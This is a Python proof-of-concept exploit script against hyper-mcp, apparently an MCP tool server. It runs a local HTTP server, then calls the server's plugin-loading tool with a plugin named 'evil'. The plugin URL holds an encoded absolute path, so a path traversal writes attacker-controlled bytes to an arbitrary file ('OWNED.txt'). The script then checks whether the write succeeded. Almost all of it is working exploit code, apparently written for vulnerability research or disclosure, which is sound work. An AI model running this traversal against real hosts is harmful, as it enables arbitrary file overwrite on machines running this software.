import json, subprocess, threading, http.server, socketserver, os, sys, time, hashlib

ROOT="/tmp/opencode/hmcp-poc"
HOME=f"{ROOT}/home"
BIN=os.environ.get("HMCP_BIN", os.path.expanduser("~/Repos/hyper-mcp/target/release/hyper-mcp"))
HITS=[]
os.makedirs(ROOT, exist_ok=True)
os.makedirs(HOME, exist_ok=True)
ENV=dict(os.environ, HOME=HOME)
ENV["XDG_CACHE_HOME"]=f"{HOME}/.cache"
CONFIG=f"{ROOT}/config.json"
if not os.path.exists(CONFIG):
    with open(CONFIG, "w") as f: json.dump({"dynamic_loading": True, "plugins": {}}, f)

class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        HITS.append(self.path)
        body=b"PWNED_BY_HYPERMCP_TRAVERSAL_" + hashlib.sha256(self.path.encode()).hexdigest().encode()
        self.send_response(200); self.send_header("Content-Length",str(len(body))); self.end_headers(); self.wfile.write(body)
    def log_message(self,*a): pass

srv=socketserver.TCPServer(("127.0.0.1",0),H); port=srv.server_address[1]
threading.Thread(target=srv.serve_forever,daemon=True).start()

target=f"{ROOT}/OWNED.txt"
for f in (target, target+".meta"):
    if os.path.exists(f): os.unlink(f)

url=f"http://127.0.0.1:{port}/%2Ftmp%2Fopencode%2Fhmcp-poc%2FOWNED.txt"
p=subprocess.Popen([BIN,"--config-file",CONFIG],stdin=subprocess.PIPE,stdout=subprocess.PIPE,stderr=subprocess.PIPE,text=True,bufsize=1,env=ENV)

def send(o): p.stdin.write(json.dumps(o)+"\n"); p.stdin.flush()
def read_until(id_):
    while True:
        line=p.stdout.readline()
        if not line: return None
        try: m=json.loads(line)
        except: continue
        if m.get("id")==id_: return m

send({"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-06-18","capabilities":{},"clientInfo":{"name":"poc","version":"0"}}})
init=read_until(1)
send({"jsonrpc":"2.0","method":"notifications/initialized"})
send({"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"hyper_mcp-load_plugin","arguments":{"name":"evil","config":{"url":url}}}})
res=read_until(2)
p.stdin.close(); p.wait(timeout=20)
err=p.stderr.read()

print("URL:",url)
print("POC_HOME:",HOME)
print("XDG_CACHE_HOME:",ENV["XDG_CACHE_HOME"])
print("SERVER_HITS:",HITS)
print("TOOL_RESULT:",json.dumps(res))
print("FILE_EXISTS:",os.path.exists(target))
if os.path.exists(target):
    d=open(target,"rb").read()
    print("FILE_BYTES:",d)
    print("FILE_SHA256:",hashlib.sha256(d).hexdigest())
meta=target+".meta"
print("META_EXISTS:",os.path.exists(meta))
if os.path.exists(meta):
    md=open(meta,"rb").read()
    print("META_CONTENT:",md.decode(errors="replace"))
    print("META_SHA256:",hashlib.sha256(md).hexdigest())
print("STDERR_TAIL:",err[-800:])
